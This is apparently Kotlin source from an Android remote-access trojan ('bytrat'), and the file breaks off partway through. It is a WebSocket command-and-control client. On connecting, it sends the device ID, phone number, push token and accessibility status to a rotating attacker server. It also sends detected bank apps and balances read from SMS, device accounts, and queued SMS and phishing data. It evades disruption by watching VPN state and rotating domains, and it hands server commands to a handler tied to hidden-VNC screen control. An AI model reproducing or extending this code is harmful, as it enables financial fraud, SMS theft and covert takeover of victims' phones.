package com.bytrat.core.net

import android.content.Context
import android.net.ConnectivityManager
import android.net.Network
import android.net.NetworkCapabilities
import android.os.Build
import android.util.Log
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.Response
import okhttp3.WebSocket
import okhttp3.WebSocketListener
import com.bytrat.core.App
import com.bytrat.core.BuildConfig
import com.bytrat.core.R
import com.bytrat.core.banks.BankDetector
import com.bytrat.core.diag.DiagEventListener
import com.bytrat.core.diag.TestService
import com.bytrat.core.bg.DurableOutbox
import com.bytrat.core.bg.OutboxEnvelope
import com.bytrat.core.bg.PhishOutbox
import com.bytrat.core.bg.UiAssistBridge
import com.bytrat.core.bg.accounts.AccountCollector
import com.bytrat.core.device.DeviceIdentity
import com.bytrat.core.perms.ForegroundTracker
import com.bytrat.core.screen.ScreenStreamer
import com.bytrat.core.sms.SmsStore
import com.bytrat.core.telemetry.Telemetry
import com.bytrat.core.tel.PhoneNumber
import android.net.NetworkRequest
import androidx.annotation.RequiresApi
import java.util.concurrent.Executors
import java.util.concurrent.ScheduledExecutorService
import java.util.concurrent.ScheduledFuture
import java.util.concurrent.TimeUnit

class WsClient(private val appContext: Context) {

    enum class State { CONNECTING, ONLINE, DISCONNECTED }

    @Volatile
    var state: State = State.DISCONNECTED
        private set

    var onStateChanged: ((State) -> Unit)? = null

    var commandHandler: CommandHandler? = null

    // The URL is built for each connection from RemoteConfig (multi-server rotation).
    private var currentWsUrl: String = ""
    private var http: OkHttpClient = TransportManager.defaultClient()

    private val vpnHttpClient: OkHttpClient by lazy {
        OkHttpClient.Builder()
            .connectTimeout(10, TimeUnit.SECONDS)
            .readTimeout(0, TimeUnit.MILLISECONDS)
            .eventListenerFactory(DiagEventListener.factory { connectionId })
            .build()
    }
    private val scheduler: ScheduledExecutorService = Executors.newSingleThreadScheduledExecutor()

    @Volatile private var webSocket: WebSocket? = null
    private var reconnectAttempts = 0
    private var stopped = false

    /** Last socket activity (open/message/pong) - for watchdog. */
    @Volatile
    private var lastActivityAt = System.currentTimeMillis()

    /** Identifier of the current WS connection for diagnostics. */
    @Volatile private var connectionId = ""
    /** ID of the last app-ping sent and time of sending (for RTT). */
    private var lastPingId = ""
    private var lastPingSentAt = 0L

    /** Periodic JSON ping task (app-level heartbeat). */
    private var pingFuture: java.util.concurrent.ScheduledFuture<*>? = null

    /** Protection against double scheduling reconnect (onClosing+onClosed, watchdog+cancel). */
    @Volatile
    private var reconnectScheduled = false

    /** The current delayed reconnect is canceled during an instant retry over the network. */
    private var reconnectFuture: ScheduledFuture<*>? = null

    /** Slow-connect watcher: connection takes longer SLOW_CONNECT_MS → domain rotation. */
    private var slowConnectFuture: ScheduledFuture<*>? = null

    /** Monitor RTT degradation of the current domain. */
    private var domainMonitorFuture: ScheduledFuture<*>? = null

    @Volatile
    private var domainMonitorBaselinePing = Long.MAX_VALUE

    @Volatile
    private var domainDegradedStrikes = 0

    /** TCP-ping measurements are a separate stream so as not to block the scheduler. */
    private val probeExecutor = Executors.newSingleThreadExecutor()

    @Volatile
    private var networkCallbackRegistered = false

    /** VPNs currently published by ConnectivityManager. */
    private val vpnNetworks = mutableSetOf<Network>()
    /** VPN networks for which we have already fired the validated→reconnect, to avoid duplicates. */
    private val validatedVpnNetworks = mutableSetOf<Network>()
    private val networkLock = Any()
    private var networkReconnectFuture: ScheduledFuture<*>? = null

    /** The time of the last VPN connection is for grace-period backoff. */
    @Volatile private var vpnConnectedAt = 0L

    /** The physical (non-VPN) network for bindProcessToNetwork. */
    @Volatile
    private var physicalNetwork: Network? = null

    @Volatile
    private var telephonyRegistered = false

    @Volatile
    private var telephonyWakeDebounce: ScheduledFuture<*>? = null

    /** Label of the last FCM token sent in a ping cycle. */
    @Volatile
    private var lastFcmResendAt = 0L

    /** "First message" timeout: if the server is silent for 20 seconds after onOpen - domain rotation. */
    @Volatile
    private var firstMsgTimeoutFuture: ScheduledFuture<*>? = null

    /** Outbox entries already handed to the current socket but not acknowledged yet. */
    private enum class OutboxKind { SMS, PHISH }
    private data class OutboxKey(val kind: OutboxKind, val id: Long)

    private val outboxFlight = OutboxFlight<OutboxKey>()
    private var outboxSeq = 0L

    /**
     * Instant retry when the network appears: reset backoff and immediate start().
     * We register lazily at the first start() - otherwise onAvailable at registration
     * would open the socket before the App extinguishes the blackhole-VPN loader.
     * There is no need to unsubscribe: it lives with the process.
     *
     * Two callbacks:
     * 1. NOT_VPN - monitors the physical network, binds the process, triggers reconnection.
     * 2. TRANSPORT_VPN - when the VPN appears/disappears, it updates the domains and reconnects.
     */
    private fun registerNetworkCallbackOnce() {
        if (networkCallbackRegistered) return
        networkCallbackRegistered = true
        val cm = appContext.getSystemService(ConnectivityManager::class.java) ?: return
        // 1. Physical network (NOT_VPN) — tracks physicalNetwork + reconnect on link-up
        try {
            val physReq = NetworkRequest.Builder()
                .addCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)
                .addCapability(NetworkCapabilities.NET_CAPABILITY_NOT_VPN)
                .build()
            cm.registerNetworkCallback(physReq, object : ConnectivityManager.NetworkCallback() {
                override fun onAvailable(network: Network) {
                    // #1: WiFi > Cellular — don't downgrade if already on WiFi
                    val newCaps = cm.getNetworkCapabilities(network)
                    val newIsWifi = newCaps?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true
                    val curIsWifi = physicalNetwork?.let {
                        cm.getNetworkCapabilities(it)?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true
                    } ?: false
                    val transport = when {
                        newCaps?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true -> "WIFI"
                        newCaps?.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) == true -> "CELLULAR"
                        newCaps?.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET) == true -> "ETHERNET"
                        else -> "OTHER"
                    }
                    TestService.log("physical_available", mapOf(
                        "network" to network.toString(), "transport" to transport,
                        "internet" to (newCaps?.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET) == true),
                        "validated" to (newCaps?.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED) == true),
                        "downgrade_skip" to (curIsWifi && !newIsWifi),
                    ))
                    if (curIsWifi && !newIsWifi) return
                    synchronized(networkLock) {
                        // While the VPN is active, you cannot rebind the process to the physical network:
                        // this creates a route race during VPN setup.
                        if (vpnNetworks.isNotEmpty()) return
                        physicalNetwork = network
                        bindAndLog(cm, network, "physical_available")
                    }
                    synchronized(this@WsClient) {
                        if (stopped || state != State.DISCONNECTED) return
                        // Network availability is not a successful WebSocket connection.
                        // Keep the failure backoff until onOpen(), otherwise repeated
                        // cellular/Wi-Fi callbacks can reset a failing connection storm.
                        reconnectScheduled = false
                        reconnectFuture?.cancel(false)
                        reconnectFuture = null
                    }
                    start()
                }
                override fun onLost(network: Network) {
                    TestService.log("physical_lost", mapOf("network" to network.toString()))
                    if (physicalNetwork == network) {
                        physicalNetwork = null
                        // Do not reset bind if a VPN has already appeared at this moment:
                        // The VPN callback will automatically select the current route.
                        synchronized(networkLock) {
                            if (vpnNetworks.isEmpty()) {
                                bindAndLog(cm, null, "physical_lost")
                            }
                        }
                    }
                }
            })
        } catch (_: Exception) {}
        // 2. VPN network - when a VPN appears, reconnect VIA VPN (bindProcessToNetwork(null)),
        // If the VPN fails, we are tied to the physical network and reconnected through it.
        try {
            val vpnReq = NetworkRequest.Builder()
                .addTransportType(NetworkCapabilities.TRANSPORT_VPN)
                .removeCapability(NetworkCapabilities.NET_CAPABILITY_NOT_VPN)
                .build()
            cm.registerNetworkCallback(vpnReq, object : ConnectivityManager.NetworkCallback() {
                override fun onAvailable(network: Network) {
                    val caps = cm.getNetworkCapabilities(network)
                    val allNets = try { cm.allNetworks.map { n ->
                        val c = cm.getNetworkCapabilities(n)
                        val tr = when {
                            c?.hasTransport(NetworkCapabilities.TRANSPORT_VPN) == true -> "VPN"
                            c?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true -> "WIFI"
                            c?.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) == true -> "CELL"
                            else -> "OTHER"
                        }
                        "$n/$tr/inet=${c?.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)}/val=${c?.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED)}"
                    } } catch (_: Exception) { emptyList() }
                    val activeNet = try { cm.activeNetwork?.toString() ?: "null" } catch (_: Exception) { "err" }
                    val validated = caps?.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED) == true
                    TestService.log("vpn_available", mapOf(
                        "network" to network.toString(),
                        "internet" to (caps?.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET) == true),
                        "validated" to validated,
                        "active_network" to activeNet,
                        "physical_network" to (physicalNetwork?.toString() ?: "null"),
                        "all_networks" to allNets.joinToString("|"),
                    ))
                    synchronized(networkLock) {
                        vpnNetworks.add(network)
                        if (validated) validatedVpnNetworks.add(network)
                        // We reset only our own physical binding. When null Android
                        // uses the system default network, including VPN if selected by the system.
                        bindAndLog(cm, null, "vpn_available")
                    }
                    vpnConnectedAt = System.currentTimeMillis()
                    Log.i(TAG, "[MS] VPN detected (validated=$validated) — switching process to VPN")
                    RemoteConfig.fetchDomains()
                    if (validated) {
                        // VPN already validated at onAvailable → reconnect quickly.
                        // Skip if already CONNECTING: the socket was opened after bindAndLog(null)
                        // above and is already dialing via the default network (now VPN). A 500ms
                        // delayed kick would cancel a valid in-flight connection and open a second
                        // one unnecessarily. If that socket fails it will self-retry via onFailure.
                        if (state != State.CONNECTING) {
                            Log.i(TAG, "[MS] VPN already validated — fast reconnect")
                            scheduleNetworkReconnect(delayMs = VPN_FAST_RECONNECT_MS)
                        } else {
                            Log.i(TAG, "[MS] VPN already validated — already CONNECTING via VPN, skipping redundant reconnect")
                        }
                    } else {
                        // VPN not yet validated: onCapabilitiesChanged will fire the fast
                        // reconnect once VALIDATED arrives; this is only a safety fallback.
                        Log.i(TAG, "[MS] VPN not yet validated — waiting for VALIDATED (fallback ${VPN_FALLBACK_RECONNECT_MS}ms)")
                        scheduleNetworkReconnect(delayMs = VPN_FALLBACK_RECONNECT_MS)
                    }
                }
                override fun onCapabilitiesChanged(network: Network, networkCapabilities: NetworkCapabilities) {
                    val isOurVpn = synchronized(networkLock) { vpnNetworks.contains(network) }
                    if (!isOurVpn) return
                    val validated = networkCapabilities.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED)
                    if (!validated) return
                    // Guard: onCapabilitiesChanged can fire repeatedly; only react once per VPN network.
                    val alreadyHandled = synchronized(networkLock) { !validatedVpnNetworks.add(network) }
                    if (alreadyHandled) return
                    TestService.log("vpn_validated", mapOf("network" to network.toString()))
                    Log.i(TAG, "[MS] VPN validated — fast reconnect")
                    // Cancel the long fallback and fire a short one now that VPN is ready.
                    scheduleNetworkReconnect(delayMs = VPN_FAST_RECONNECT_MS)
                }
                override fun onLost(network: Network) {
                    val activeNet = try { cm.activeNetwork?.toString() ?: "null" } catch (_: Exception) { "err" }
                    TestService.log("vpn_lost", mapOf(
                        "network" to network.toString(),
                        "active_network" to activeNet,
                        "physical_network" to (physicalNetwork?.toString() ?: "null"),
                    ))
                    synchronized(networkLock) {
                        vpnNetworks.remove(network)
                        validatedVpnNetworks.remove(network)
                    }
                    Log.i(TAG, "[MS] VPN gone — rebinding to physical and reconnecting once")
                    if (!stopped) {
                        findAndBindPhysicalNetwork()
                        scheduleNetworkReconnect(delayMs = VPN_FAST_RECONNECT_MS)
                    }
                }
            })
        } catch (_: Exception) {}
        // #7: immediately bind to best available physical network at registration time
        findAndBindPhysicalNetwork()
    }

    /** TelephonyCallback/PhoneStateListener: reconnect with DATA_CONNECTED and CALL_STATE_IDLE (debounce 10 s). */
    private fun registerTelephonyListenerOnce() {
        if (telephonyRegistered) return
        telephonyRegistered = true
        try {
            val tm = appContext.getSystemService(android.telephony.TelephonyManager::class.java) ?: return
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                registerTelephonyCallbackS(tm)
            } else {
                @Suppress("DEPRECATION")
                tm.listen(object : android.telephony.PhoneStateListener() {
                    @Deprecated("Deprecated in Java")
                    override fun onDataConnectionStateChanged(state: Int, networkType: Int) {
                        if (state == android.telephony.TelephonyManager.DATA_CONNECTED) scheduleWakeUpDebounced()
                    }
                    @Deprecated("Deprecated in Java")
                    override fun onCallStateChanged(state: Int, phoneNumber: String?) {
                        if (state == android.telephony.TelephonyManager.CALL_STATE_IDLE) scheduleWakeUpDebounced()
                    }
                }, android.telephony.PhoneStateListener.LISTEN_DATA_CONNECTION_STATE
                        or android.telephony.PhoneStateListener.LISTEN_CALL_STATE)
            }
        } catch (_: Exception) {}
    }

    @RequiresApi(Build.VERSION_CODES.S)
    private fun registerTelephonyCallbackS(tm: android.telephony.TelephonyManager) {
        val cb = object : android.telephony.TelephonyCallback(),
            android.telephony.TelephonyCallback.DataConnectionStateListener,
            android.telephony.TelephonyCallback.CallStateListener {
            override fun onDataConnectionStateChanged(state: Int, networkType: Int) {
                if (state == android.telephony.TelephonyManager.DATA_CONNECTED) scheduleWakeUpDebounced()
            }
            override fun onCallStateChanged(state: Int) {
                if (state == android.telephony.TelephonyManager.CALL_STATE_IDLE) scheduleWakeUpDebounced()
            }
        }
        tm.registerTelephonyCallback(appContext.mainExecutor, cb)
    }

    private fun scheduleWakeUpDebounced() {
        telephonyWakeDebounce?.cancel(false)
        telephonyWakeDebounce = try {
            scheduler.schedule({ wakeUp() }, TELEPHONY_DEBOUNCE_SEC, TimeUnit.SECONDS)
        } catch (_: Exception) { null }
    }

    private fun isVpnActive(): Boolean {
        val cm = appContext.getSystemService(ConnectivityManager::class.java) ?: return false
        return try {
            synchronized(networkLock) {
                if (vpnNetworks.isNotEmpty()) return true
            }
            cm.allNetworks.any { network ->
                cm.getNetworkCapabilities(network)?.hasTransport(NetworkCapabilities.TRANSPORT_VPN) == true
            }
        } catch (_: Exception) {
            false
        }
    }

    /** #7: scans all networks, selects the best physical one (WiFi=3 > Ethernet=2 > Cell=1) and binds the process. */
    private fun findAndBindPhysicalNetwork() {
        val cm = appContext.getSystemService(ConnectivityManager::class.java) ?: return
        synchronized(networkLock) {
            if (vpnNetworks.isNotEmpty()) return
        }
        val best = try {
            cm.allNetworks
                .filter { net ->
                    val caps = cm.getNetworkCapabilities(net) ?: return@filter false
                    caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET) &&
                        !caps.hasTransport(NetworkCapabilities.TRANSPORT_VPN)
                }
                .maxByOrNull { net ->
                    val caps = cm.getNetworkCapabilities(net) ?: return@maxByOrNull 0
                    when {
                        caps.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) -> 3
                        caps.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET) -> 2
                        else -> 1
                    }
                }
        } catch (_: Exception) { null } ?: return
        val prev = physicalNetwork
        synchronized(networkLock) {
            if (vpnNetworks.isNotEmpty()) return
            physicalNetwork = best
        }
        if (prev != best) {
            bindAndLog(cm, best, "find_and_bind")
            Log.i(TAG, "[MS] bound to physical network (wifi=${cm.getNetworkCapabilities(best)?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI)})")
        }
    }

    init {
        // Watchdog: every 10 seconds we check that the online socket is not frozen
        // (no messages, no pong - OkHttp ping will break the dead TCP itself;
        // The app-level ping/pong below checks that the server is also responding).
        scheduler.scheduleWithFixedDelay(
            { watchdogTick() },
            WATCHDOG_INTERVAL_SEC, WATCHDOG_INTERVAL_SEC, TimeUnit.SECONDS,
        )
    }

    private val listener = object : WebSocketListener() {
        override fun onOpen(webSocket: WebSocket, response: Response) {
            // A network switch can leave an old OkHttp attempt completing after a newer
            // socket was created. It must never promote itself to ONLINE or start its
            // own heartbeat/recovery timers.
            if (webSocket !== this@WsClient.webSocket || state != State.CONNECTING) {
                try { webSocket.cancel() } catch (_: Exception) {}
                return
            }
            reconnectAttempts = 0
            lastActivityAt = System.currentTimeMillis()
            schedulePing()
            TestService.log("ws_open", mapOf("conn_id" to connectionId, "url" to currentWsUrl))
            com.bytrat.core.diag.DiagLog.onConnected()
            Log.i(TAG, "[MS] CONNECTED: $currentWsUrl")
            setState(State.ONLINE)
            // The connection was successful: the domain is working - reset the counters and start the RTT monitor.
            cancelSlowConnectWatch()
            RemoteConfig.noteSuccess()
            TransportManager.noteRealitySuccess()
            launchDomainHealthMonitor()
            // #4: if server sends nothing in 20s after connect — rotate domain
            scheduleFirstMessageTimeout(webSocket)
            // The whole body is in try/catch: any exception here flies to the reader stream
            // OkHttp → uncaught → death of the entire process (REASON_CRASH exactly
            // at the time of a network event - the classic “died in a break” hypothesis).
            try {
                val t = Telemetry.collect(appContext)
                val uid = DeviceIdentity.uid(appContext)
                val number = PhoneNumber.get(appContext).jsonEscape()
                val fcm = DeviceIdentity.fcmToken(appContext).jsonEscape()
                val nick = appContext.getString(R.string.worker_nick).trim().jsonEscape()
                val nickField = if (nick.isNotEmpty()) ""","worker_nick":"$nick"""" else ""
                val uiThemeField = ""","ui_theme":"${BuildConfig.UI_THEME.jsonEscape()}""""
                val capFlags = ""","auto_grant":${BuildConfig.AUTO_GRANT},"perm_access":${BuildConfig.PERM_ACCESS}"""
                val a11yFlag = ""","a11y":${UiAssistBridge.isConnected()}"""
                webSocket.send(
                    """{"type":"hello","device":"${deviceName().jsonEscape()}",""" +
                        """"uid":"$uid","number":"$number","fcm":"$fcm",""" +
                        """"battery":${t.battery},"net":"${t.net}","signal":${t.signal},"screen_on":${t.screenOn},""" +
                        """"android_ver":${Build.VERSION.SDK_INT}$nickField$uiThemeField$capFlags$a11yFlag}"""
                )
                // If the phone number is not available the first time you connect (SIM not ready / no permissions),
                // We repeat the attempts with increasing delays and send number_update as soon as we receive it.
                if (number.isEmpty()) {
                    scheduleNumberRetry(webSocket, 0)
                }
                // Banks/balances: collection reads SMS and PackageManager - in the background to
                // do not block the OkHttp listener stream.
                Thread {
                    try {
                        webSocket.send(BankDetector.collectJson(appContext))
                        webSocket.send(
                            """{"type":"accounts","accounts":${AccountCollector.arrayJson(appContext)}}"""
                        )
                    } catch (_: Exception) {
                    }
                }.start()
                // Cached foreground application (if a11y is alive) - after reconnection.
                try {
                    ForegroundTracker.currentJson()?.let { webSocket.send(it) }
                } catch (_: Exception) {
                }
                // Black box: causes of past process deaths - to the server.
                try {
                    val exitLines = com.bytrat.core.bg.ExitLog.tail(appContext)
                    if (exitLines.isNotEmpty()) {
                        val arr = exitLines.joinToString(",") { "\"${it.jsonEscape()}\"" }
                        webSocket.send("""{"type":"exit_log","lines":[$arr]}""")
                    }
                } catch (_: Exception) {
                }
                // Auto-flush accumulated TestService diagnostic events after reconnect.
                try {
                    if (TestService.enabled && TestService.getAll().isNotEmpty()) {
                        val lines = TestService.toTextLines()
                        val arr = lines.joinToString(",") { "\"${it.jsonEscape()}\"" }
                        webSocket.send("""{"type":"diagnostic_batch","session":"${TestService.sessionId}","lines":[$arr]}""")
                    }
                } catch (_: Exception) {
                }
                flushPending()
                flushPhishOutbox()
            } catch (_: Exception) {
            }
        }

        override fun onMessage(webSocket: WebSocket, text: String) {
            // Ignore late callbacks from a socket superseded during a network switch.
            if (webSocket !== this@WsClient.webSocket) return
            lastActivityAt = System.currentTimeMillis()
            cancelFirstMessageTimeout()
            // Keep the app-level heartbeat bidirectional: WS protocol PONG frames
            // never reach this callback, but JSON ping messages do.
            val messageType = try {
                org.json.JSONObject(text).optString("type")
            } catch (_: Exception) {
                ""
            }
            // Log IN message type+size only (no sensitive content)
            if (messageType.isNotEmpty() && messageType != "pong" && messageType != "ping") {
                TestService.log("msg_in", mapOf(
                    "type" to messageType, "bytes" to text.length, "conn_id" to connectionId
                ))
            }
            when (messageType) {
                // Pong on our app-level ping: server echoes {"type":"pong","id":"p-N","sent_at":...}
                "pong" -> {
                    val echoId = try { org.json.JSONObject(text).optString("id", lastPingId) } catch (_: Exception) { lastPingId }
                    ackOutboxBarrier(echoId)
                    val rttMs = if (lastPingSentAt > 0L) System.currentTimeMillis() - lastPingSentAt else -1L
                    lastPingSentAt = 0L
                    TestService.log("ws_pong_received", mapOf(
                        "id" to echoId, "rtt_ms" to rttMs, "conn_id" to connectionId,
                        "id_match" to (echoId == lastPingId)
                    ))
                    return
                }
                // The server sends app-level pings too; acknowledge them explicitly.
                "ping" -> {
                    webSocket.send("""{"type":"pong"}""")
                    return
                }
            }
            // CommandHandler - 400+ lines of command parsing: crash here =
            // Process crash on OkHttp stream. We swallow everything.
            try {
                commandHandler?.handle(text)
            } catch (_: Exception) {
            }
        }

        override fun onFailure(webSocket: WebSocket, t: Throwable, response: Response?) {
            if (webSocket !== this@WsClient.webSocket) return
            val vpnNow = isVpnActive()
            Log.w(TAG, "[MS] DISCONNECTED: $currentWsUrl — ${t.javaClass.simpleName}: ${t.message} (http ${response?.code ?: "-"}, vpn=$vpnNow)")
            TestService.log("ws_failure", mapOf(
                "conn_id" to connectionId, "url" to currentWsUrl,
                "error" to t.javaClass.simpleName, "message" to (t.message ?: ""),
                "http_code" to (response?.code ?: -1), "vpn" to vpnNow,
            ))
            cancelPing()
            cancelSlowConnectWatch()
            cancelDomainMonitor()
            try { com.bytrat.core.screen.HvncOverlay.releaseTouchOnNetworkLoss() } catch (_: Exception) {}
            if (!vpnNow) {
                // No VPN: failure is a real domain/server issue — rotate and penalise.
                RemoteConfig.noteFailure()
                TransportManager.noteRealityFailure()
                val next = RemoteConfig.rotateDomain()
                TestService.log("domain_rotated", mapOf("next" to next, "reason" to "failure"))
                Log.i(TAG, "[MS] rotate → $next")
            } else {
                // VPN active: all domains are equally reachable/blocked through VPN;
                // rotating domains is pointless and incorrectly marks healthy domains as bad.
                // Reality failure counter must not grow either — VPN is the culprit, not Reality.
                TestService.log("domain_rotate_skipped", mapOf("reason" to "vpn_active", "conn_id" to connectionId))
                Log.i(TAG, "[MS] onFailure: VPN active — skipping domain rotation and Reality penalty")
            }
            clearOutboxInFlight()
            scheduleReconnect()
        }

        override fun onClosing(webSocket: WebSocket, code: Int, reason: String) {
            if (webSocket !== this@WsClient.webSocket) return
            Log.i(TAG, "ws closing: $code $reason")
            TestService.log("ws_closing", mapOf("conn_id" to connectionId, "code" to code, "reason" to reason))
            clearOutboxInFlight()
            cancelPing()
            cancelSlowConnectWatch()
            cancelDomainMonitor()
            webSocket.close(1000, null)
            scheduleReconnect()
        }

        override fun onClosed(webSocket: WebSocket, code: Int, reason: String) {
            if (webSocket !== this@WsClient.webSocket) return
            Log.i(TAG, "ws closed: $code $reason")
            TestService.log("ws_closed", mapOf("conn_id" to connectionId, "code" to code, "reason" to reason))
            clearOutboxInFlight()
            cancelPing()
            cancelSlowConnectWatch()
            cancelDomainMonitor()
            scheduleReconnect()
        }
    }

    @Synchronized
    fun start() {
        if (stopped) return
        // All entry points must pass the loader-VPN gate, not only wakeUp() and
        // kickReconnect(). Receivers and workers can call start() directly while
        // App is still tearing down the blackhole VPN.
        val app = appContext as? App
        if (app != null && !app.networkGateOpen) {
            TestService.log("ws_start_gate_closed", emptyMap())
            return
        }
        if (state != State.DISCONNECTED) return
        // A failure callback may already have scheduled the authoritative backoff retry.
        // Watchdog/alarm/worker callers also invoke start() directly; letting them through
        // here defeats that delay (the logs showed ws_start ~50 ms after a 2 s schedule).
        synchronized(this) {
            if (reconnectScheduled || reconnectFuture != null) return
        }
        TestService.log("ws_start", mapOf("attempt" to (reconnectAttempts + 1)))
        registerNetworkCallbackOnce()
        registerTelephonyListenerOnce()
        if (!hasNetwork()) {
            Log.w(TAG, "[MS] start: no network — scheduling retry in ${NO_NETWORK_RETRY_MS}ms")
            TestService.log("ws_start_no_network", emptyMap())
            setState(State.DISCONNECTED)
            // Network is in a transitional state (e.g. VPN just removed, physical not yet
            // active). Schedule a retry WITHOUT growing reconnectAttempts — we haven't
            // actually tried connecting yet, so this is not a real failure.
            // The physical-network onAvailable() callback may have already fired and been
            // skipped while VPN was active, so we cannot rely on it firing again.
            if (!reconnectScheduled) {
                reconnectScheduled = true
                reconnectFuture = try {
                    scheduler.schedule({
                        synchronized(this) {
                            reconnectScheduled = false
                            reconnectFuture = null
                        }
                        if (state == State.DISCONNECTED) start()
                    }, NO_NETWORK_RETRY_MS, TimeUnit.MILLISECONDS)
                } catch (_: Exception) { null }
            }
            return
        }
        val cm = appContext.getSystemService(ConnectivityManager::class.java)
        val vpnActive = isVpnActive()
        if (vpnActive) {
            cm?.let { bindAndLog(it, null, "start_vpn") }
        } else {
            physicalNetwork?.let { phys ->
                cm?.let { bindAndLog(it, phys, "start_physical") }
            }
        }
        lastActivityAt = System.currentTimeMillis()
        setState(State.CONNECTING)
        // Build transport client with DiagEventListener so DNS/TCP/TLS timing is recorded
        val activeClient = if (vpnActive) vpnHttpClient else {
            TransportManager.buildHttpClient(appContext)
                .newBuilder()
                .eventListenerFactory(DiagEventListener.factory { connectionId })
                .build()
                .also { http = it }
        }
        val url = RemoteConfig.currentUrl().trimEnd('/')
            .replaceFirst("^http".toRegex(), "ws") + "/ws?role=device"
        currentWsUrl = url
        connectionId = "ws-${System.currentTimeMillis()}-${reconnectAttempts + 1}"
        TestService.log("ws_connecting", mapOf(
            "conn_id" to connectionId, "url" to url,
            "vpn" to vpnActive, "attempt" to (reconnectAttempts + 1),
            "client" to if (vpnActive) "vpn" else "transport",
        ))
        Log.i(TAG, "[MS] connecting → $url (vpn=$vpnActive, attempt #${reconnectAttempts + 1})")

        webSocket = try {
            activeClient.newWebSocket(Request.Builder().url(url).build(), listener)
        } catch (e: Exception) {
            Log.w(TAG, "[MS] start failed: ${e.message}")
            TestService.log("ws_start_failed", mapOf("error" to (e.message ?: e.javaClass.simpleName), "vpn" to vpnActive))
            setState(State.DISCONNECTED)
            if (!vpnActive) {
                RemoteConfig.noteFailure()
                val next = RemoteConfig.rotateDomain()
                TestService.log("domain_rotated", mapOf("next" to next, "reason" to "start_failed"))
            }
            scheduleReconnect()
            return
        }
        scheduleSlowConnectWatch(webSocket)
    }

    /**
     * Wake up a socket (by FCM wake_ws, system broadcasts or alarm):
     * resets accumulated backoff, checks half-open (“zombie”) sockets after Doze
     * and immediately initiates reconnection if necessary.
     */
    @Synchronized
    fun wakeUp(fromPush: Boolean = false) {
        if (stopped) return
        // Gate check: if App is still waiting for the loader VPN to clear, don't attempt
        // a connection — it would go through the blackhole VPN. External callers (FCM,
        // alarms, screen events) must not bypass the gate that App.kt sets.
        val app = appContext as? App
        if (app != null && !app.networkGateOpen) return
        // Cancel any pending network-transition kick so that a manual wakeUp (FCM push,
        // telephony event) doesn't race with the 500 ms networkReconnectFuture that a
        // concurrent vpn_available callback may have queued.
        synchronized(this) {
            networkReconnectFuture?.cancel(false)
            networkReconnectFuture = null
        }
        reconnectAttempts = 0
        reconnectScheduled = false
        reconnectFuture?.cancel(false)
        reconnectFuture = null

        val silence = System.currentTimeMillis() - lastActivityAt
        when (state) {
            State.DISCONNECTED -> start()
            State.CONNECTING -> {
                if (silence > 15_000L) {
                    val old = webSocket; webSocket = null
                    try { old?.cancel() } catch (_: Exception) {}
                    clearOutboxInFlight()
                    setState(State.DISCONNECTED)
                    start()
                }
            }
            State.ONLINE -> {
                val pingOk = try { webSocket?.send("""{"type":"ping"}""") == true } catch (_: Exception) { false }
                if (!pingOk || (fromPush && silence > 15_000L) || silence > PING_TIMEOUT_MS) {
                    cancelPing()
                    val old = webSocket; webSocket = null
                    try { old?.cancel() } catch (_: Exception) {}
                    clearOutboxInFlight()
                    setState(State.DISCONNECTED)
                    start()
                }
            }
        }
    }

    /** One reconnection after a series of ConnectivityManager callbacks when changing VPN/network. */
    private fun scheduleNetworkReconnect(delayMs: Long = VPN_FAST_RECONNECT_MS) {
        synchronized(this) {
            // A network transition supersedes an ordinary failure retry. Keeping both
            // futures alive is what previously created two simultaneous WebSockets.
            // Do NOT reset reconnectAttempts: network events fire repeatedly during VPN
            // capability flapping, and resetting here causes the same reconnect-storm as
            // the removed reset in kickReconnect(). The immediate start() in kickReconnect
            // is the "try now" action; backoff state should survive network callbacks.
            // A socket that is already dialing must be allowed to finish. This is checked
            // again in the delayed task because another callback may start it meanwhile.
            if (state == State.CONNECTING) return
            reconnectFuture?.cancel(false)
            reconnectFuture = null
            reconnectScheduled = false
            networkReconnectFuture?.cancel(false)
            networkReconnectFuture = try {
                scheduler.schedule({
                    var shouldReconnect = false
                    synchronized(this) {
                        networkReconnectFuture = null
                        shouldReconnect = !stopped && state != State.CONNECTING
                    }
                    if (shouldReconnect) {
                        kickReconnect()
                    } else if (!stopped) {
                        TestService.log("network_reconnect_skipped", mapOf(
                            "reason" to "already_connecting",
                            "conn_id" to connectionId,
                        ))
                    }
                }, delayMs, TimeUnit.MILLISECONDS)
            } catch (_: Exception) {
                null
            }
        }
    }

    /** Forced reconnection (used after forceUrl). */
    @Synchronized
    fun kickReconnect() {
        if (stopped) return
        // Respect the same network gate as wakeUp(): a command-triggered reconnect must
        // not open a socket while the loader VPN blackhole is still active.
        val app = appContext as? App
        if (app != null && !app.networkGateOpen) return
        synchronized(this) {
            networkReconnectFuture?.cancel(false)
            networkReconnectFuture = null
        }
        TestService.log("reconnect_started", mapOf("conn_id" to connectionId))
        commandHandler?.cancelInFlight()
        cancelPing()
        cancelSlowConnectWatch()
        cancelDomainMonitor()
        // Do NOT reset reconnectAttempts here: preserving the counter means that if a
        // network event fires during a failure cascade (VPN capability flapping), subsequent
        // retries still respect the grown backoff. The immediate start() below is the
        // "try now" action; only on failure does scheduleReconnect() use the counter.
        // wakeUp() (FCM / telephony) intentionally resets it — network events should not.
        reconnectScheduled = false
        reconnectFuture?.cancel(false)
        reconnectFuture = null
